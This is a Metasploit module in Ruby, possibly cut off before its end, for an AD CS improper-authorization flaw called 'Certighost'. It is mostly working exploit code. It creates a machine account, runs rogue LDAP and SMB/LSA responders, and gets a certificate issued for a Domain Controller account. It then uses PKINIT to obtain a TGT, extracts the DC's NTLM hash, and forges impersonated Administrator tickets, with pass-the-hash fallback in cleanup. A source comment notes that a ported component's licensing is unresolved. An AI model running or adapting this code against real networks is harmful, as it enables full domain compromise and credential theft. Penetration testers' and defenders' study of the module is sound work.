##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::SMB::Client::Authenticated
  alias connect_smb_client connect

  include Msf::Exploit::Remote::Kerberos::Client

  include Msf::Exploit::Remote::LDAP
  include Msf::Auxiliary::Report
  include Msf::Exploit::Remote::MsIcpr
  include Msf::Exploit::Remote::MsSamr::Account

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Active Directory Certificate Services (AD CS) DC impersonation (Certighost)',
        'Description' => %q{
          This module exploits an improper authorization vulnerability in Active
          Directory Certificate Services (AD CS), a.k.a. "Certighost". A
          low-privileged domain user creates a machine account and enrolls for a
          certificate while supplying attacker-controlled `cdc` (client DC) and
          `rmd` (remote domain) request attributes. Because the CA does not
          verify that the `cdc` target is a legitimate Domain Controller, it
          "chases" the identity lookup to an attacker-controlled host and issues
          a certificate bound to a target Domain Controller account. That
          certificate is then used with PKINIT to obtain a Ticket-Granting
          Ticket (TGT) for the DC account, from which the DC NTLM hash and an
          impersonated TGS can be obtained (as in the Certifried module).

          The module stands up rogue LDAP and SMB/LSA listeners that answer
          the CA's chase lookup with fabricated DC identity data, using a
          Netlogon secure channel to validate the CA's NTLM authentication.
        },
        'License' => MSF_LICENSE,
        'Author' => [
          'Aniq Fakhrul', # Discovery / original PoC
          'h0j3n', # Discovery / technical analysis
          'enp7s0d' # MSF module
        ],
        'References' => [
          ['CVE', '2026-54121'],
          ['URL', 'https://github.com/aniqfakhrul/CVE-2026-54121'],
          ['URL', 'https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26'],
          # The rogue LDAP/SMB-LSA responder protocol handling in this module was
          # ported from nafiez's standalone reference implementation. That source
          # repository carries no explicit license (verified via the GitHub API);
          # this is UNRESOLVED and must be settled (reach out for permission,
          # reimplement independently from the protocol spec, or drop the port)
          # before this module can go upstream. See local branch memory/notes.
          ['URL', 'https://github.com/nafiez/Metasploit-CVE-2026-54121-Certighost']
        ],
        'Notes' => {
          'AKA' => [ 'Certighost' ],
          'Reliability' => [],
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [ IOC_IN_LOGS ]
        },
        'Actions' => [
          [ 'REQUEST_CERT', { 'Description' => 'Request a certificate impersonating the DC via chase poisoning' } ],
          [ 'AUTHENTICATE', { 'Description' => 'Same as REQUEST_CERT but also authenticate (PKINIT)' } ],
          [ 'PRIVESC', { 'Description' => 'Full privilege escalation attack' } ]
        ],
        'DefaultAction' => 'PRIVESC',
        'DefaultOptions' => {
          'RPORT' => 445,
          'SSL' => true,
          'DOMAIN' => ''
        }
      )
    )

    register_options([
      # Using USERNAME, PASSWORD and DOMAIN options defined by the LDAP mixin
      OptString.new('DC_NAME', [ true, 'Name of the domain controller to impersonate' ]),
      OptInt.new('LDAP_PORT', [true, 'LDAP port (default is 389 and default encrypted is 636)', 636]),
      OptString.new('DOMAIN', [true, 'The Fully Qualified Domain Name (FQDN). Ex: mydomain.local']),
      OptString.new('USERNAME', [true, 'The username to authenticate with']),
      OptString.new('PASSWORD', [true, 'The password to authenticate with']),
      # --- Certighost-specific: where the CA chases to ---
      OptAddress.new('ROGUE_HOST', [ true, 'Address the rogue directory responder binds to (the CA MUST be able to reach this)' ]),
      OptInt.new('ROGUE_LDAP_PORT', [ true, 'Port for the rogue LDAP responder the CA chases to', 389 ]),
      OptInt.new('ROGUE_LSA_PORT', [ true, 'Port for the rogue LSA/SMB responder the CA chases to', 445 ]),
      OptString.new(
        'SPN', [
          false,
          'The Service Principal Name used to request an additional impersonated TGS, format is "service_name/FQDN" '\
          '(e.g. "ldap/dc01.mydomain.local"). Note that, independently of this option, a TGS for "cifs/<DC_NAME>.<DOMAIN>"'\
          ' will always be requested.',
        ],
        conditions: %w[ACTION == PRIVESC]
      ),
      OptString.new(
        'IMPERSONATE', [
          true,
          'The user on whose behalf a TGS is requested (it will use S4U2Self/S4U2Proxy to request the ticket)',
          'Administrator'
        ],
        conditions: %w[ACTION == PRIVESC]
      )
    ])

    deregister_options('CERT_TEMPLATE', 'ALT_DNS', 'ALT_UPN', 'PFX', 'ON_BEHALF_OF', 'SMBUser', 'SMBPass', 'SMBDomain')
  end

  def run
    @privesc_success = false
    @computer_created = false
    @responders_started = false

    opts = {}
    validate_options
    unless can_add_computer?
      fail_with(Failure::NoAccess, 'Machine account quota is zero, this user cannot create a computer account')
    end

    # 1. Burn a machine account from the account quota (same primitive as Certifried).
    ghost_name = "GHOST#{Rex::Text.rand_text_alpha(8).upcase}$"
    ghost_pass = Rex::Text.rand_text_alphanumeric(32)
    opts[:tree] = connect_smb
    computer_info = add_account(:computer, opts.merge(account_name: ghost_name, account_password: ghost_pass))
    @computer_created = true
    disconnect_smb(opts.delete(:tree))

    # 2. Stand up the rogue directory the CA will "chase" to.
    start_rogue_responders(computer_info)
    @responders_started = true

    # 3. Enroll as the new machine, injecting the malicious chase attributes.
    dc_fqdn = "#{datastore['DC_NAME'].delete_suffix('$')}.#{datastore['DOMAIN']}"
    opts = {
      username: computer_info.name,
      password: computer_info.password
    }
    opts[:tree] = connect_smb(opts)
    opts[:cert_template] = 'Machine'
    opts[:alt_dns] = dc_fqdn
    opts[:extra_attributes] = {
      'cdc' => datastore['ROGUE_HOST'],
      'rmd' => dc_fqdn
    }
    cert = icpr_request_certificate(opts)
    fail_with(Failure::UnexpectedReply, 'Unable to request the certificate.') unless cert

    if ['AUTHENTICATE', 'PRIVESC'].include?(action.name)
      credential, key = get_tgt(cert)
      fail_with(Failure::UnexpectedReply, 'Unable to request the TGT.') unless credential && key

      get_ntlm_hash(credential, key)
    end

    if action.name == 'PRIVESC'
      # Always request a TGS for `cifs/...` SPN, since we need it to properly delete the computer account
      default_spn = "cifs/#{datastore['DC_NAME'].delete_suffix('$')}.#{datastore['DOMAIN']}"
      request_ticket(credential, default_spn)
      @privesc_success = true

      # If requested, get an additional TGS
      if datastore['SPN'].present? && datastore['SPN'].casecmp(default_spn) != 0
        begin
          request_ticket(credential, datastore['SPN'])
        rescue Rex::Proto::Kerberos::Model::Error::KerberosError => e
          print_error("Unable to get the additional TGS for #{datastore['SPN']}: #{e.message}")
        end
      end
    end
  rescue MsSamrConnectionError, MsIcprConnectionError, SmbIpcConnectionError => e
    fail_with(Failure::Unreachable, e.message)
  rescue MsSamrAuthenticationError, MsIcprAuthenticationError, MsIcprAuthorizationError, SmbIpcAuthenticationError => e
    fail_with(Failure::NoAccess, e.message)
  rescue MsSamrNotFoundError, MsIcprNotFoundError => e
    fail_with(Failure::NotFound, e.message)
  rescue MsSamrBadConfigError => e
    fail_with(Failure::BadConfig, e.message)
  rescue MsSamrUnexpectedReplyError, MsIcprUnexpectedReplyError => e
    fail_with(Failure::UnexpectedReply, e.message)
  rescue MsSamrUnknownError, MsIcprUnknownError => e
    fail_with(Failure::Unknown, e.message)
  rescue Rex::Proto::Kerberos::Model::Error::KerberosError => e
    fail_with(Failure::Unknown, e.message)
  ensure
    stop_rogue_responders if @responders_started
    if @computer_created
      print_status("Deleting the computer account #{computer_info&.name}")
      disconnect_smb(opts.delete(:tree)) if opts[:tree]
      tree = cleanup_connect(computer_info&.name)
      if tree
        begin
          delete_account(tree: tree, account_name: computer_info&.name)
        rescue MsSamrUnknownError => e
          print_warning("Unable to delete the computer account, this will have to be done manually with an Administrator account (#{e.message})")
        end
        begin
          disconnect_smb(tree)
        rescue StandardError
          nil
        end
      end
    end
  end

  def cleanup_connect(account_name)
    dc_fqdn = "#{datastore['DC_NAME'].delete_suffix('$')}.#{datastore['DOMAIN']}"

    if @privesc_success
      begin
        datastore['SMB::Auth'] = Msf::Exploit::Remote::AuthOption::KERBEROS
        datastore['Smb::Rhostname'] = dc_fqdn
        datastore['SMBDomain'] = datastore['DOMAIN']
        datastore['DomainControllerRhost'] = rhost
        return connect_smb(username: datastore['IMPERSONATE'])
      rescue StandardError => e
        vprint_warning("Kerberos cleanup login failed: #{e.message}")
      end
    end

    if @dc_ntlm_hash.present?
      begin
        vprint_status('Falling back to pass-the-hash with the DC machine account')
        dc_name = datastore['DC_NAME'].dup.downcase
        dc_name += '$' unless dc_name.end_with?('$')
        datastore['SMB::Auth'] = Msf::Exploit::Remote::AuthOption::NTLM
        datastore['SMBUser'] = dc_name
        datastore['SMBPass'] = @dc_ntlm_hash
        datastore['SMBDomain'] = datastore['DOMAIN']
        return connect_smb
      rescue StandardError => e
        vprint_warning("Pass-the-hash cleanup login failed: #{e.message}")
      end
    end

    begin
      datastore['SMB::Auth'] = Msf::Exploit::Remote::AuthOption::NTLM
      return connect_smb
    rescue StandardError => e
      print_warning("Cleanup login failed; delete #{account_name} manually (#{e.message})")
      nil
    end
  end

  # ---------------------------------------------------------------------------
  # Rogue chase responders
  #
  # When the CA "chases" the cdc value it performs:
  #   1. LDAP bind + search against ROGUE_HOST:ROGUE_LDAP_PORT for the DC object
  #   2. SMB/LSARPC connect against ROGUE_HOST:ROGUE_LSA_PORT for SID/name
  #      resolution (LsarOpenPolicy, LsarQueryInformationPolicy)
  #
  # We stand up minimal servers that return the target DC's identity so the CA
  # issues the certificate bound to that account. NTLM authentication from the
  # CA is validated via a Netlogon secure channel (NetrLogonSamLogonWithFlags)
  # to obtain a session key for SMB signing and LDAP sealing.
  # ---------------------------------------------------------------------------
  def start_rogue_responders(computer_info)
    @rogue_computer_name = computer_info.name
    @rogue_computer_password = computer_info.password
    @rogue_computer_ntlm_hash = compute_ntlm_hash(@rogue_computer_password)
    @rogue_threads = []
    @rogue_servers = []
    @nl_mutex = Mutex.new

    discover_domain_info

    begin
      setup_netlogon_oracle
      @ntlm_validate = true
      print_good('Netlogon oracle ready for NTLM validation')
    rescue StandardError => e
      print_warning("Netlogon oracle setup failed (#{e.class}: #{e.message})")
      print_warning('NTLM validation disabled; if the CA requires SMB signing the chase will fail')
      @ntlm_validate = false
    end

    listener = datastore['ROGUE_HOST']
    ldap_port = datastore['ROGUE_LDAP_PORT'].to_i
    lsa_port = datastore['ROGUE_LSA_PORT'].to_i

    ldap_server = TCPServer.new(listener, ldap_port)
    @rogue_servers << ldap_server
    ldap_thread = ::Thread.new { rogue_ldap_accept_loop(ldap_server) }
    @rogue_threads << ldap_thread

    smb_server = TCPServer.new(listener, lsa_port)
    @rogue_servers << smb_server
    smb_thread = ::Thread.new { rogue_smb_accept_loop(smb_server) }
    @rogue_threads << smb_thread

    print_good("Rogue LDAP listening on #{listener}:#{ldap_port}")
    print_good("Rogue SMB/LSA listening on #{listener}:#{lsa_port}")
    print_status('Waiting for CA to chase...')
  end

  def stop_rogue_responders
    vprint_status('Stopping rogue chase responders')
    @rogue_threads&.each { |t| t.kill if t&.alive? }
    @rogue_servers&.each do |s|
      s.close
    rescue StandardError
      nil
    end
    nl_oracle_reset
  end

  def validate_options
    if datastore['USERNAME'].blank?
      fail_with(Failure::BadConfig, 'USERNAME not set')
    end
    if datastore['PASSWORD'].blank?
      fail_with(Failure::BadConfig, 'PASSWORD not set')
    end
    if datastore['DOMAIN'].blank?
      fail_with(Failure::BadConfig, 'DOMAIN not set')
    end
    unless datastore['DOMAIN'].match(/.+\..+/)
      fail_with(Failure::BadConfig, 'DOMAIN format must be FQDN (ex: mydomain.local)')
    end
    if datastore['CA'].blank?
      fail_with(Failure::BadConfig, 'CA not set')
    end
    if datastore['DC_NAME'].blank?
      fail_with(Failure::BadConfig, 'DC_NAME not set')
    end
    if datastore['SPN'].present? && !datastore['SPN'].match(%r{.+/.+\..+\..+})
      fail_with(Failure::BadConfig, 'SPN format must be <service_name>/<hostname>.<FQDN> (ex: cifs/dc01.mydomain.local)')
    end
  end

  def connect_smb(opts = {})
    username = opts[:username] || datastore['USERNAME']
    password = opts[:password] || datastore['PASSWORD']
    domain = opts[:domain] || datastore['DOMAIN']
    datastore['SMBUser'] = username
    datastore['SMBPass'] = password
    datastore['SMBDomain'] = domain

    if datastore['SMB::Auth'] == Msf::Exploit::Remote::AuthOption::KERBEROS
      vprint_status("Connecting SMB with #{username}.#{domain} using Kerberos authentication")
    else
      vprint_status("Connecting SMB with #{username}.#{domain}:#{password}")
    end
    begin
      connect_smb_client
    rescue Rex::ConnectionError, RubySMB::Error::RubySMBError => e
      fail_with(Failure::Unreachable, e.message)
    end

    begin
      smb_login
    rescue Rex::Proto::SMB::Exceptions::Error, RubySMB::Error::RubySMBError => e
      fail_with(Failure::NoAccess, "Unable to authenticate ([#{e.class}] #{e})")
    end
    report_service(
      host: rhost,
      port: rport,
      host_name: simple.client.default_name,
      proto: 'tcp',
      name: 'smb',
      info: "Module: #{fullname}, last negotiated version: SMBv#{simple.client.negotiated_smb_version} (dialect = #{simple.client.dialect})"
    )

    begin
      simple.client.tree_connect("\\\\#{sock.peerhost}\\IPC$")
    rescue RubySMB::Error::RubySMBError => e
      fail_with(Failure::Unreachable, "Unable to connect to the remote IPC$ share ([#{e.class}] #{e})")
    end
  end

  def disconnect_smb(tree)
    vprint_status('Disconnecting SMB')
    tree.disconnect! if tree
    simple.client.disconnect!
  rescue RubySMB::Error::RubySMBError => e
    print_warning("Unable to disconnect SMB ([#{e.class}] #{e})")
  end

  def can_add_computer?
    vprint_status('Requesting the ms-DS-MachineAccountQuota value to see if we can add any computer accounts...')

    quota = nil
    begin
      ldap_connection do |ldap|
        ldap_options = {
          filter: Net::LDAP::Filter.eq('objectclass', 'domainDNS'),
          attributes: 'ms-DS-MachineAccountQuota',
          return_result: false
        }
        ldap.search(ldap_options) do |entry|
          quota = entry['ms-ds-machineaccountquota']&.first&.to_i
        end
      end
    rescue Net::LDAP::Error => e
      print_error("LDAP error: #{e.class}: #{e.message}")
    end

    if quota.blank?
      print_warning('Received no result when trying to obtain ms-DS-MachineAccountQuota. Adding a computer account may not work.')
      return true
    end

    vprint_status("ms-DS-MachineAccountQuota = #{quota}")
    quota > 0
  end

  def print_ldap_error(ldap)
    opres = ldap.get_operation_result
    msg = "LDAP error #{opres.code}: #{opres.message}"
    unless opres.error_message.to_s.empty?
      msg += " - #{opres.error_message}"
    end
    print_error(msg)
  end

  def ldap_connection
    ldap_peer = "#{rhost}:#{datastore['LDAP_PORT']}"
    base = datastore['DOMAIN'].split('.').map { |dc| "dc=#{dc}" }.join(',')
    ldap_options = {
      port: datastore['LDAP_PORT'],
      base: base
    }

    ldap_connect(ldap_options) do |ldap|
      if ldap.get_operation_result.code != 0
        print_ldap_error(ldap)
        break
      end
      print_good("Successfully authenticated to LDAP (#{ldap_peer})")
      yield ldap
    end
  end

  def get_tgt(cert)
    dc_name = datastore['DC_NAME'].dup.downcase
    dc_name += '$' unless dc_name.ends_with?('$')
    username, realm = extract_user_and_realm(cert.certificate, dc_name, datastore['DOMAIN'])
    print_status("Attempting PKINIT login for #{username}@#{realm}")
    begin
      server_name = "krbtgt/#{realm}"
      tgt_result = send_request_tgt_pkinit(
        pfx: cert,
        client_name: username,
        realm: realm,
        server_name: server_name,
        rport: 88
      )
      print_good('Successfully authenticated with certificate')

      report_service(
        host: rhost,
        port: rport,
        name: 'Kerberos-PKINIT',
        proto: 'tcp',
        info: "Module: #{fullname}, Realm: #{realm}"
      )

      ccache = Rex::Proto::Kerberos::CredentialCache::Krb5Ccache.from_responses(tgt_result.as_rep, tgt_result.decrypted_part)
      Msf::Exploit::Remote::Kerberos::Ticket::Storage.store_ccache(ccache, host: rhost, framework_module: self)

      [ccache.credentials.first, tgt_result.krb_enc_key[:key]]
    rescue Rex::Proto::Kerberos::Model::Error::KerberosError => e
      case e.error_code
      when Rex::Proto::Kerberos::Model::Error::ErrorCodes::KDC_ERR_CERTIFICATE_MISMATCH
        print_error("Failed: #{e.message}, Target system is likely not vulnerable to Certighost")
      else
        print_error("Failed: #{e.message}")
      end
      nil
    end
  end

  def get_ntlm_hash(credential, key)
    dc_name = datastore['DC_NAME'].dup.downcase
    dc_name += '$' unless dc_name.ends_with?('$')
    print_status("Trying to retrieve NT hash for #{dc_name}")

    realm = datastore['DOMAIN'].downcase

    authenticator = Msf::Exploit::Remote::Kerberos::ServiceAuthenticator::Base.new(
      host: rhost,
      realm: realm,
      username: dc_name,
      framework: framework,
      framework_module: self
    )
    tgs_ticket, _tgs_auth = authenticator.u2uself(credential)

    session_key = Rex::Proto::Kerberos::Model::EncryptionKey.new(
      type: credential.keyblock.enctype.value,
      value: credential.keyblock.data.value
    )
    ticket_enc_part = Rex::Proto::Kerberos::Model::TicketEncPart.decode(
      tgs_ticket.enc_part.decrypt_asn1(session_key.value, Rex::Proto::Kerberos::Crypto::KeyUsage::KDC_REP_TICKET)
    )
    value = OpenSSL::ASN1.decode(ticket_enc_part.authorization_data.elements[0][:data]).value[0].value[1].value[0].value
    pac = Rex::Proto::Kerberos::Pac::Krb5Pac.read(value)
    pac_info_buffer = pac.pac_info_buffers.find do |buffer|
      buffer.ul_type == Rex::Proto::Kerberos::Pac::Krb5PacElementType::CREDENTIAL_INFORMATION
    end
    unless pac_info_buffer
      print_error('NTLM hash not found in PAC')
      return
    end

    serialized_pac_credential_data = pac_info_buffer.buffer.pac_element.decrypt_serialized_data(key)
    ntlm_hash = serialized_pac_credential_data.data.extract_ntlm_hash
    @dc_ntlm_hash = ntlm_hash
    print_good("Found NTLM hash for #{dc_name}: #{ntlm_hash}")
    report_ntlm(realm, dc_name, ntlm_hash)
  end

  def report_ntlm(domain, user, hash)
    jtr_format = Metasploit::Framework::Hashes.identify_hash(hash)
    service_data = {
      address: rhost,
      port: rport,
      service_name: 'smb',
      protocol: 'tcp',
      workspace_id: myworkspace_id
    }
    credential_data = {
      module_fullname: fullname,
      origin_type: :service,
      private_data: hash,
      private_type: :ntlm_hash,
      jtr_format: jtr_format,
      username: user,
      realm_key: Metasploit::Model::Realm::Key::ACTIVE_DIRECTORY_DOMAIN,
      realm_value: domain
    }.merge(service_data)

    credential_core = create_credential(credential_data)

    login_data = {
      core: credential_core,
      status: Metasploit::Model::Login::Status::UNTRIED
    }.merge(service_data)

    create_credential_login(login_data)
  end

  def request_ticket(credential, spn)
    print_status("Getting TGS impersonating #{datastore['IMPERSONATE']}@#{datastore['DOMAIN']} (SPN: #{spn})")

    dc_name = datastore['DC_NAME'].dup.downcase
    dc_name += '$' if !dc_name.ends_with?('$')

    options = {
      host: rhost,
      realm: datastore['DOMAIN'],
      username: dc_name,
      framework: framework,
      framework_module: self
    }

    authenticator = Msf::Exploit::Remote::Kerberos::ServiceAuthenticator::Base.new(**options)

    sname = Rex::Proto::Kerberos::Model::PrincipalName.new(
      name_type: Rex::Proto::Kerberos::Model::NameType::NT_SRV_INST,
      name_string: spn.split('/')
    )
    auth_options = {
      sname: sname,
      impersonate: datastore['IMPERSONATE']
    }
    authenticator.s4u2self(credential, auth_options)
  end

  # ===========================================================================
  # Rogue chase responder constants and structures
  # ===========================================================================

  SMB2_MAGIC = "\xFE\x53\x4D\x42".b.freeze
  SMB2_HDR_SIZE = 64

  NL_SIGNATURE_HMAC_MD5 = 0x0077
  NL_SEAL_RC4 = 0x007A
  NL_AUTHN_NETLOGON = 0x44
  NL_AUTHN_LEVEL_PRIVACY = 0x06
  NL_AUTH_MSG_NETBIOS_DOMAIN = 0x01
  NL_AUTH_MSG_NETBIOS_HOST = 0x02
  NL_AUTH_MSG_NETBIOS_HOST_UTF8 = 0x10
  NDR_TRANSFER_SYNTAX_UUID = '8a885d04-1ceb-11c9-9fe8-08002b104860'.freeze
  NETLOGON_NEGOTIATE_FLAGS = 0x600FFFFF
  NETLOGON_NETWORK_TRANSITIVE_INFO = 6
  NETLOGON_VALIDATION_SAM_INFO4 = 6

  NTLM_SIGN_C2S = "session key to client-to-server signing key magic constant\x00".b.freeze
  NTLM_SIGN_S2C = "session key to server-to-client signing key magic constant\x00".b.freeze
  NTLM_SEAL_C2S = "session key to client-to-server sealing key magic constant\x00".b.freeze
  NTLM_SEAL_S2C = "session key to server-to-client sealing key magic constant\x00".b.freeze

  # Custom BinData types for the Netlogon SamLogon RPC call

  class NrpcString < RubySMB::Dcerpc::Ndr::NdrStruct
    default_parameters byte_align: 4
    endian :little

    ndr_uint16 :str_length
    ndr_uint16 :maximum_length
    ndr_byte_array_ptr :buffer

    def assign_bytes(val)
      val = val.to_s.b
      self.buffer = val
      self.str_length = val.bytesize
      self.maximum_length = val.bytesize
      self
    end
  end

  class NetlogonLogonIdentityInfo < RubySMB::Dcerpc::Ndr::NdrStruct
    default_parameters byte_align: 4
    endian :little

    rpc_unicode_string :logon_domain_name
    ndr_uint32 :parameter_control
    ndr_uint32 :reserved_low
    ndr_uint32 :reserved_high
    rpc_unicode_string :user_name
    rpc_unicode_string :workstation
  end

  class NetlogonNetworkInfo < RubySMB::Dcerpc::Ndr::NdrStruct
    default_parameters byte_align: 4
    endian :little

    netlogon_logon_identity_info :identity
    ndr_fixed_byte_array :lm_challenge, initial_length: 8
    nrpc_string :nt_challenge_response
    nrpc_string :lm_challenge_response
  end

  class NetlogonNetworkInfoPtr < NetlogonNetworkInfo
    extend RubySMB::Dcerpc::Ndr::PointerClassPlugin
  end

  class NetlogonAuthenticatorPtr < RubySMB::Dcerpc::Netlogon::NetlogonAuthenticator
    extend RubySMB::Dcerpc::Ndr::PointerClassPlugin
  end

  class NetrLogonGetCapabilitiesRequest < BinData::Record
    attr_reader :opnum

    endian :little

    ndr_conf_var_wide_stringz :server_name
    ndr_wide_stringz_ptr      :computer_name
    netlogon_authenticator    :authenticator
    netlogon_authenticator    :return_authenticator
    ndr_uint32                :query_level

    def initialize_instance
      super
      @opnum = 21
    end
  end

  class NetrLogonSamLogonWithFlagsRequest < BinData::Record
    attr_reader :opnum

    endian :little

    ndr_wide_stringz_ptr       :logon_server
    ndr_wide_stringz_ptr       :computer_name
    netlogon_authenticator_ptr :authenticator
    netlogon_authenticator_ptr :return_authenticator
    ndr_enum                   :logon_level
    ndr_enum                   :logon_information_tag
    netlogon_network_info_ptr  :logon_network_transitive
    ndr_enum                   :validation_level
    ndr_uint32                 :extra_flags

    def initialize_instance
      super
      @opnum = 45
    end
  end

  class LsaQueryPolicyDnsResponse < BinData::Record
    endian :little

    ndr_uint32                   :info_ptr_refid
    ndr_uint32                   :policy_information_class
    lsapr_policy_dns_domain_info :info
    ndr_uint32                   :error_status
  end

  private

  # ===========================================================================
  # Domain discovery helpers
  # ===========================================================================

  def rogue_domain_dn
    datastore['DOMAIN'].split('.').map { |dc| "dc=#{dc}" }.join(',')
  end

  def rogue_domain_short
    datastore['DOMAIN'].split('.').first.upcase
  end

  def discover_domain_info
    print_status('Discovering domain info for rogue responders...')
    ldap_connection do |ldap|
      # Domain SID
      ldap.search(
        base: rogue_domain_dn,
        filter: '(objectClass=*)',
        scope: Net::LDAP::SearchScope_BaseObject,
        attributes: %w[objectSid objectGUID]
      ) do |entry|
        raw_sid = entry[:objectsid]&.first
        @rogue_domain_sid = binary_sid_to_string(raw_sid) if raw_sid
        @rogue_domain_guid = entry[:objectguid]&.first || ("\x00".b * 16)
      end

      # Target DC info
      dc_name = datastore['DC_NAME']
      dc_sam = dc_name.end_with?('$') ? dc_name : "#{dc_name}$"
      filter = "(&(objectCategory=computer)(sAMAccountName=#{dc_sam}))"
      ldap.search(
        base: rogue_domain_dn,
        filter: filter,
        attributes: %w[sAMAccountName dNSHostName objectSid]
      ) do |entry|
        @rogue_target_dc_sam = entry[:samaccountname]&.first || dc_sam
        @rogue_target_dc_dns = entry[:dnshostname]&.first
        raw = entry[:objectsid]&.first
        @rogue_target_dc_sid = raw if raw
      end

      # Fallback: search for any DC if the first query didn't match
      if @rogue_target_dc_dns.nil?
        filter2 = '(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))'
        ldap.search(
          base: rogue_domain_dn,
          filter: filter2,
          attributes: %w[sAMAccountName dNSHostName objectSid]
        ) do |entry|
          @rogue_target_dc_sam ||= entry[:samaccountname]&.first
          @rogue_target_dc_dns ||= entry[:dnshostname]&.first
          @rogue_target_dc_sid ||= entry[:objectsid]&.first
        end
      end
    end

    @rogue_target_dc_sam ||= datastore['DC_NAME']
    @rogue_target_dc_sam += '$' unless @rogue_target_dc_sam.end_with?('$')
    @rogue_target_dc_dns ||= "#{datastore['DC_NAME'].chomp('$')}.#{datastore['DOMAIN']}"
    @rogue_domain_guid ||= "\x00".b * 16

    vprint_status("  Domain SID: #{@rogue_domain_sid || '(unknown)'}")
    vprint_status("  Target DC: #{@rogue_target_dc_sam} (#{@rogue_target_dc_dns})")
  end

  def binary_sid_to_string(sid_bytes)
    return sid_bytes if sid_bytes.is_a?(String) && sid_bytes.start_with?('S-')

    raw = sid_bytes.is_a?(String) ? sid_bytes.b : sid_bytes.to_s.b
    return 'S-0-0' if raw.length < 8

    rev = raw[0].ord
    count = raw[1].ord
    auth = raw[2, 6].rjust(8, "\x00").unpack1('Q>')
    subs = []
    count.times do |i|
      offset = 8 + (i * 4)
      break if offset + 4 > raw.length

      subs << raw[offset, 4].unpack1('V')
    end
    "S-#{rev}-#{auth}-" + subs.join('-')
  end

  def sid_string_to_binary(sid_str)
    parts = sid_str.to_s.split('-')
    return nil unless parts[0].to_s.downcase == 's' && parts.length >= 3

    rev = parts[1].to_i
    auth = parts[2].to_i
    subs = parts[3..].to_a.map(&:to_i)
    [rev, subs.length].pack('CC') + [auth].pack('Q>')[2, 6] + subs.pack('V*')
  rescue StandardError
    nil
  end

  # ===========================================================================
  # Netlogon secure channel
  # ===========================================================================

  def compute_ntlm_hash(password)
    OpenSSL::Digest::MD4.digest(password.encode('UTF-16LE')).unpack1('H*')
  end

  def setup_netlogon_oracle
    @nl_comp_name_flat = @rogue_computer_name.chomp('$')
    @nl_comp_nt_bin = [@rogue_computer_ntlm_hash].pack('H*')
    @nl_auth_ts = 0

    nl_bind_netlogon

    @nl_client_challenge = SecureRandom.random_bytes(8)
    vprint_status("  Netlogon: NetrServerReqChallenge for #{@nl_comp_name_flat}")
    rc = nl_rpc('NetrServerReqChallenge',
                primary_name: nl_primary_name,
                computer_name: @nl_comp_name_flat,
                client_challenge: @nl_client_challenge)
    unless rc.error_status.to_i.zero?
      raise "NetrServerReqChallenge failed: 0x#{rc.error_status.to_i.to_s(16).rjust(8, '0')}"
    end

    @nl_server_challenge = rc.server_challenge.to_binary_s
    @nl_session_key = nl_session_key_strong(@nl_comp_nt_bin, @nl_client_challenge, @nl_server_challenge)
    @nl_credential = nl_compute_credential(@nl_client_challenge, @nl_session_key)

    vprint_status("  Netlogon: NetrServerAuthenticate3 for #{@rogue_computer_name}")
    a3 = nl_rpc('NetrServerAuthenticate3',
                primary_name: nl_primary_name,
                account_name: @rogue_computer_name,
                secure_channel_type: :WorkstationSecureChannel,
                computer_name: @nl_comp_name_flat,
                client_credential: @nl_credential,
                flags: NETLOGON_NEGOTIATE_FLAGS)
    unless a3.error_status.to_i.zero?
      raise "NetrServerAuthenticate3 refused: 0x#{a3.error_status.to_i.to_s(16).rjust(8, '0')}"
    end

    expected = nl_compute_credential(@nl_server_challenge, @nl_session_key)
    if a3.server_credential.to_binary_s == expected
      vprint_good('  Netlogon: server credential verified')
    else
      vprint_warning('  Netlogon: server credential mismatch')
    end

    @nl_auth_cred = @nl_credential.dup
    @nl_auth_ts = Time.now.to_i
    vprint_good("  Netlogon: secure channel established (flags 0x#{a3.negotiate_flags.to_i.to_s(16)})")

    nl_enable_sealing
    nl_get_capabilities
  end

  def nl_oracle_reset
    if @nl_sock
      begin
        @nl_sock.close
      rescue StandardError
        nil
      end
    end
    @nl_sock = nil
    @nl_sealed = false
    @nl_dcerpc = nil
    @nl_return_auth = nil
    @nl_session_key = nil
    @nl_auth_cred = nil
  end

  def epm_find_netlogon_port(dc_ip)
    vprint_status('  Querying endpoint mapper for Netlogon TCP port...')
    epm_sock = Rex::Socket::Tcp.create(
      'PeerHost' => dc_ip,
      'PeerPort' => 135,
      'ConnectTimeout' => 10,
      'Context' => { 'Msf' => framework, 'MsfExploit' => self }
    )

    epm_uuid = 'e1af8308-5d1f-11c9-91a4-08002b14a0fa'
    epm_handle = Rex::Proto::DCERPC::Handle.new(
      [epm_uuid, '3.0'], 'ncacn_ip_tcp', dc_ip, [135]
    )
    dce = Rex::Proto::DCERPC::Client.new(
      epm_handle, epm_sock,
      { 'Msf' => framework, 'MsfExploit' => self }
    )

    netlogon_uuid = RubySMB::Dcerpc::Netlogon::UUID.dup.downcase
    port = nil
    hnd = nil

    loop do
      data = if hnd.nil?
               [0, 0, 0, 0, 0, 0, 0, 0, 0, 1].pack('V*')
             else
               break if hnd == [0, 0, 0, 0, 1].pack('V*')

               [0, 0, 0, 0, 0].pack('V*') + hnd
             end

      dce.call(2, data)
      break if dce.last_response.nil? ||
               dce.last_response.stub_data.nil? ||
               dce.last_response.stub_data.length < 40 ||
               dce.last_response.stub_data[36, 4] == "\xd6\xa0\xc9\x16"

      buf = dce.last_response.stub_data
      hnd ||= buf[4, 20]

      nlen = buf[60, 4].unpack1('V')
      soff = nlen + 72
      soff += 1 while (soff % 4 != 0)
      rcnt = buf[soff, 2].unpack1('v')
      soff += 2

      entry_uuid = nil
      entry_port = nil
      entry_prot = nil
      entry_type = nil

      1.upto(rcnt) do |i|
        rlen = buf[soff, 2].unpack1('v')
        soff += 2
        if i == 1
          entry_uuid = Rex::Proto::DCERPC::UUID.uuid_unpack(buf[soff + 1, 16])
        end
        entry_type = buf[soff, 1].unpack1('C') if i > 3
        soff += rlen
        xlen = buf[soff, 2].unpack1('v')
        soff += 2
        if entry_type == 7
          entry_prot = 'tcp'
          entry_port = buf[soff, 2].unpack1('n')
        end
        soff += xlen
      end

      if entry_uuid == netlogon_uuid && entry_prot == 'tcp' && entry_port
        port = entry_port
        break
      end

